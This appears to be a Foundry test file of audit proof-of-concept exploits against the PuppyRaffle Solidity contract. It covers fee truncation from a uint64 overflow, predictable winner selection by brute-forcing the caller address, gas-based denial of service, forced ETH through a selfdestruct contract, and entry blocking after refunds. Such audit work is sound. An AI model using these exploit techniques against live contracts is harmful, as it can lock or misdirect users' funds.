// SPDX-License-Identifier: MIT
pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";

contract ForceSend {
    constructor(address payable target) payable {
        selfdestruct(target);
    }
}

contract FindingsPoC is Test {
    PuppyRaffle raffle;
    address feeAddr = address(99);
    uint256 fee = 1 ether;
    uint256 duration = 1 days;

    function setUp() public {
        raffle = new PuppyRaffle(fee, feeAddr, duration);
        vm.deal(address(this), 1000 ether);
    }

    function _players(uint256 n, uint256 offset) internal pure returns (address[] memory a) {
        a = new address[](n);
        for (uint256 i = 0; i < n; i++) a[i] = address(uint160(1000 + offset + i));
    }

    // H-2: a 100-player round makes the fee 20 ETH, which is above uint64 max (about 18.45 ETH)
    function test_totalFeesTruncation() public {
        raffle.enterRaffle{value: 100 ether}(_players(100, 0));
        vm.warp(block.timestamp + duration + 1);
        raffle.selectWinner();
        assertEq(uint256(raffle.totalFees()), 20 ether - 2**64); // truncated, not 20 ether
        vm.expectRevert("PuppyRaffle: There are currently players active!");
        raffle.withdrawFees();
    }

    // H-3: the caller can pick the winner by choosing which address calls selectWinner
    function test_randomnessPredictable() public {
        address[] memory ps = _players(4, 0);
        raffle.enterRaffle{value: 4 ether}(ps);
        vm.warp(block.timestamp + duration + 1);
        address attacker = ps[2];
        address caller;
        for (uint256 i = 0; i < 1000; i++) {
            address c = address(uint160(50000 + i));
            if (uint256(keccak256(abi.encodePacked(c, block.timestamp, block.difficulty))) % 4 == 2) {
                caller = c;
                break;
            }
        }
        require(caller != address(0), "no caller found");
        vm.prank(caller);
        raffle.selectWinner();
        assertEq(raffle.previousWinner(), attacker);
    }

    // M-1: entry cost grows with the number of existing players
    function test_duplicateCheckDoS() public {
        uint256 g = gasleft();
        raffle.enterRaffle{value: 1 ether}(_players(1, 0));
        uint256 gasFirst = g - gasleft();

        raffle.enterRaffle{value: 199 ether}(_players(199, 1));

        g = gasleft();
        raffle.enterRaffle{value: 1 ether}(_players(1, 500));
        uint256 gasLate = g - gasleft();

        emit log_named_uint("gas first entrant", gasFirst);
        emit log_named_uint("gas entrant 201", gasLate);
        assertGt(gasLate, gasFirst * 10);
    }

    // M-2: 1 wei of forced ETH makes withdrawFees revert even with no active players
    function test_forcedEthLocksFees() public {
        raffle.enterRaffle{value: 4 ether}(_players(4, 0));
        vm.warp(block.timestamp + duration + 1);
        raffle.selectWinner();
        assertEq(address(raffle).balance, uint256(raffle.totalFees())); // healthy before the attack

        new ForceSend{value: 1 wei}(payable(address(raffle)));
        vm.expectRevert("PuppyRaffle: There are currently players active!");
        raffle.withdrawFees();
    }

        // Candidate: two refunded slots (both address(0)) make every later enterRaffle revert
    function test_twoRefundsBlockEntries() public {
        address[] memory ps = _players(4, 0);
        raffle.enterRaffle{value: 4 ether}(ps);
        raffle.enterRaffle{value: 1 ether}(_players(1, 800)); // control: entry works before any refund
        vm.prank(ps[0]);
        raffle.refund(0);
        vm.prank(ps[1]);
        raffle.refund(1);

        vm.expectRevert("PuppyRaffle: Duplicate player");
        raffle.enterRaffle{value: 1 ether}(_players(1, 900));
    }
}